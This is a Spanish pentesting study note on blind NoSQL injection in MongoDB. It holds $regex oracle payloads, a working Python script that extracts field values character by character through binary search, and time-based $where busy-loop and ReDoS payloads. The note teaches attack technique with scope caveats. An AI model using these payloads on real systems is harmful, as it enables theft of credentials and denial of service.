---
tags:
  - Web/Red-Team
  - NoSQLi
  - Pentesting/Explotacion
Descripción: "Montar el oráculo booleano, descubrir longitud y charset antes de volcar, y la búsqueda binaria con clases de carácter que baja el coste de 32 a 6 peticiones por carácter"
Fecha de actualización: 2026-12-17
Nota previa: "[[04 - Extracción de datos in-band]]"
Nota siguiente: "[[06 - Inyección en el aggregation pipeline]]"
Area: "[[NoSQL Injection.base|NoSQL Injection]]"
---

Cuando la aplicación **no refleja** el dato —solo responde distinto según la consulta case algo o no— estamos en **blind NoSQL injection**. Se extrae carácter a carácter con un oráculo booleano y `$regex` anclado, igual que en la [[04 - Extracción de datos boolean-based|blind SQLi]] pero con operadores en lugar de `substring()`.

La diferencia entre hacerlo bien y hacerlo mal son dos órdenes de magnitud en número de peticiones. El orden correcto es: **oráculo → longitud → charset → valor**.

# Paso 1: el oráculo booleano

Una app de seguimiento de paquetes envía `{"trackingNum": <valor>}` y el servidor filtra por él. Un número válido devuelve los datos del envío; uno inválido, `This tracking number does not exist`. Esa diferencia es el oráculo:

```javascript
{"trackingNum": {"$ne": "x"}}   // ¿existe algún doc? → sí (positivo)
{"trackingNum": {"$eq": "x"}}   // → "no existe"       (negativo)
```

> [!important]+ Calibrar el oráculo antes de volcar nada
> <mark style="background: #8000E1A6;">Verifica el oráculo con un caso conocido-verdadero y uno conocido-falso antes de lanzar el bucle</mark>. Un oráculo mal calibrado no falla: extrae basura silenciosamente, y lo descubres media hora después. Los `assert` del script de abajo existen por eso. Cualquier diferencia observable sirve: "existe/no existe", `Content-Length`, código HTTP, presencia de una cabecera, tiempo. Idéntico a la [[03 - Diseño del oráculo booleano|construcción del oráculo en blind SQLi]].

Un detalle que arruina muchos scripts: si el indicador positivo es una subcadena que **también** aparece en la página de error (por ejemplo, el propio nombre del campo en un formulario), el oráculo da siempre `True`. Elige un marcador que solo exista en una de las dos respuestas, o compara el `Content-Length` exacto.

# Paso 2: la longitud, antes que el valor

Conocer la longitud evita gastar peticiones probando el carácter N+1 de un valor que ya terminó, y permite paralelizar por posición. `$regex` con un cuantificador exacto lo da en pocas peticiones:

```javascript
{"trackingNum": {"$regex": "^.{36}$"}}   // ¿mide exactamente 36? 
{"trackingNum": {"$regex": "^.{30,40}$"}} // ¿está entre 30 y 40?
```

<mark style="background: #ADCCFFA6;">Con búsqueda binaria sobre el rango, la longitud sale en ~7 peticiones para cualquier valor de hasta 128 caracteres</mark> (`^.{0,64}$` → `^.{0,32}$` → …). Es la inversión más rentable de toda la extracción.

# Paso 3: el charset, antes que el valor

Probar `[a-zA-Z0-9]` entero cuando el valor es hexadecimal desperdicia el 80 % de los intentos. Una pasada de 5-6 peticiones acota el alfabeto:

```javascript
{"$regex": "^[0-9a-f]+$"}        // ¿solo hex en minúscula?
{"$regex": "^[0-9]+$"}           // ¿solo dígitos?
{"$regex": "^[A-Za-z0-9_-]+$"}   // ¿base64url?
{"$regex": "[^A-Za-z0-9]"}       // ¿contiene algún carácter especial?
```

El formato del dato también se infiere del contexto: un `ObjectId` es `[0-9a-f]{24}`, un UUIDv4 tiene guiones en posiciones fijas, un JWT tiene dos puntos, un hash bcrypt empieza por `$2b$`.

# Paso 4: extracción con `$regex` anclado

Con el oráculo, el valor se adivina prefijo a prefijo usando `^` para anclar al inicio:

```javascript
{"trackingNum": {"$regex": "^.*"}}    // casa todo → control positivo
{"trackingNum": {"$regex": "^0"}}     // ¿empieza por 0? → no
{"trackingNum": {"$regex": "^3"}}     // → sí → primer carácter = 3
{"trackingNum": {"$regex": "^32"}}    // → sí → segundo = 2
```

<mark style="background: #ADCCFFA6;">Cada positivo extiende el prefijo conocido</mark>; se repite hasta completar la longitud ya averiguada.

> [!danger]+ El gotcha que rompe la mitad de los scripts: el prefijo va dentro de una regex
> Si el valor extraído contiene `.`, `+`, `*`, `(`, `[`, `$`, `?`, `|` o `\`, concatenarlo crudo al patrón produce una **regex distinta** de la que crees. Un prefijo `a.b` casa con `axb`, así que el script "confirma" caracteres que no están. <mark style="background: #FF5582A6;">Hay que escapar el prefijo acumulado en cada iteración</mark> — `re.escape()` en Python — y escapar también el candidato antes de probarlo. Es el bug silencioso más común al extraer emails, rutas o contraseñas; con hex o dígitos no se nota nunca, y por eso los labs no lo enseñan.

# La optimización que importa: búsqueda binaria con clases de carácter

Probar el charset carácter a carácter cuesta, de media, N/2 peticiones por posición. Las clases de carácter de la regex permiten preguntar "¿está en esta mitad del alfabeto?" y hacer **búsqueda binaria**, bajando a ⌈log₂N⌉:

```javascript
{"$regex": "^32[0-7]"}       // ¿el tercer carácter está en 0-7?  → sí
{"$regex": "^32[0-3]"}       // ¿en 0-3?                          → no
{"$regex": "^32[4-5]"}       // ¿en 4-5?                          → no  ⇒ es 6 o 7
{"$regex": "^32[6]"}         // → sí ⇒ es 6
```

| Charset | Lineal (media) | Binaria | Mejora |
| - | - | - | - |
| `[0-9a-f]` (16) | 8 | 4 | 2× |
| `[a-z0-9]` (36) | 18 | 6 | 3× |
| `[A-Za-z0-9]` (62) | 31 | 6 | 5× |
| Imprimibles (95) | 48 | 7 | 7× |

<mark style="background: #FFB86CA6;">Para un valor de 36 caracteres sobre un alfabeto de 62, la diferencia es 1.116 peticiones frente a 216</mark> — de minutos a segundos, y mucho menos ruido en los logs del objetivo. La versión equivalente con `$where` y `charCodeAt()` está en [[07 - Server-Side JavaScript Injection|SSJI]], pero con clases de carácter no hace falta JavaScript: funciona con `$regex` puro, también en Atlas.

# El script

Patrón reutilizable: una función `oracle()` que devuelve `True`/`False`, y el bucle de búsqueda binaria por posición.

```python
#!/usr/bin/env python3
import re, requests

URL     = "http://TARGET/index.php"
FIELD   = "trackingNum"
CHARSET = "0123456789abcdef"       # ajustar tras el paso 3
MARKER  = '"trackingNum"'          # presente SOLO en la respuesta positiva
S       = requests.Session()

def oracle(pattern: str) -> bool:
    r = S.post(URL, json={FIELD: {"$regex": pattern}}, timeout=10)
    return MARKER in r.text

def length(maxlen=128) -> int:
    lo, hi = 0, maxlen
    while lo < hi:                                  # binaria sobre la longitud
        mid = (lo + hi) // 2
        if oracle(f"^.{{0,{mid}}}$"): hi = mid
        else: lo = mid + 1
    return lo

def char_at(prefix: str) -> str | None:
    cands = list(CHARSET)
    while len(cands) > 1:                           # binaria sobre el charset
        half = cands[:len(cands)//2]
        cls  = "[" + "".join(re.escape(c) for c in half) + "]"
        if oracle(f"^{re.escape(prefix)}{cls}"): cands = half
        else: cands = cands[len(cands)//2:]
    return cands[0] if oracle(f"^{re.escape(prefix)}{re.escape(cands[0])}") else None

# Calibración obligatoria: sin estos dos asserts no se vuelca nada
assert oracle(".*")        is True,  "el oráculo no distingue el caso positivo"
assert oracle("^zzzzzzzz") is False, "el oráculo da positivo siempre — revisa MARKER"

n, value = length(), ""
print(f"[+] longitud = {n}")
for i in range(n):
    c = char_at(value)
    if c is None:
        print(f"[!] sin candidato en la posición {i} — amplía CHARSET"); break
    value += c
    print(f"\r[+] {value}", end="", flush=True)
print(f"\n[+] valor = {value}")
```

Tres detalles del script que no son cosméticos: `requests.Session()` reutiliza la conexión TCP (reduce a la mitad el tiempo total), `re.escape()` cierra el gotcha de la regex, y los `assert` abortan antes de generar basura.

# Cuando no hay diferencia observable: time-based

Si la respuesta es byte a byte idéntica en ambos casos, queda forzar un retardo. MongoDB no tiene función de espera, así que hay dos vías:

```javascript
// A) Bucle ocupado dentro de $where — requiere JS server-side habilitado
{"$where": "if(this.pass.match(/^a/)){ var d=Date.now(); while(Date.now()-d<2000){} } return true"}

// B) ReDoS con regex catastrófica — funciona también en Atlas, sin $where
{"pass": {"$regex": "^(a+)+$"}}
```

<mark style="background: #FF5582A6;">La opción A es un DoS por diseño</mark>: bloquea un hilo del motor por cada documento evaluado. Fuera de alcance en bug bounty sin permiso explícito, y en un engagement se acota a una consulta que devuelva un único documento. La opción B es más sutil pero menos predecible: depende de la longitud del campo y del motor de regex.

# Paralelizar con cabeza

La extracción es secuencial por naturaleza (el carácter N+1 necesita el prefijo), pero sí se paraleliza:

- **Por posición**, si conoces la longitud y usas `^.{i}X` en vez de prefijos acumulados: cada posición es independiente. Cuesta más peticiones por carácter pero todas caben en un *thread pool*.
- **Por documento**, combinando el filtro de extracción con un `$and` que fije el `_id` o el email del documento objetivo.
- **Por campo**, extrayendo `email`, `password` y `role` del mismo documento en paralelo.

Con un `ThreadPoolExecutor` de 10 hilos, el volcado de 36 caracteres baja de ~20 s a ~3 s. <mark style="background: #FFB8EBA6;">Pero 10 hilos contra un login también es la firma más obvia posible en los logs</mark> — ver [[16 - Detección y telemetría de NoSQLi|detección]] antes de decidir el paralelismo en un objetivo con SOC.

Cuando la entrada no llega a un filtro sino a un pipeline de agregación, la inyección deja de ser de lectura: [[06 - Inyección en el aggregation pipeline]].

> [!info]+ Fuentes
> - [PortSwigger — Exploiting blind NoSQL injection](https://portswigger.net/web-security/nosql-injection#exploiting-syntax-injection-to-extract-data)
> - [MongoDB — `$regex` (sintaxis PCRE2 y uso de índices)](https://www.mongodb.com/docs/manual/reference/operator/query/regex/)
> - [Python — `re.escape`](https://docs.python.org/3/library/re.html#re.escape)
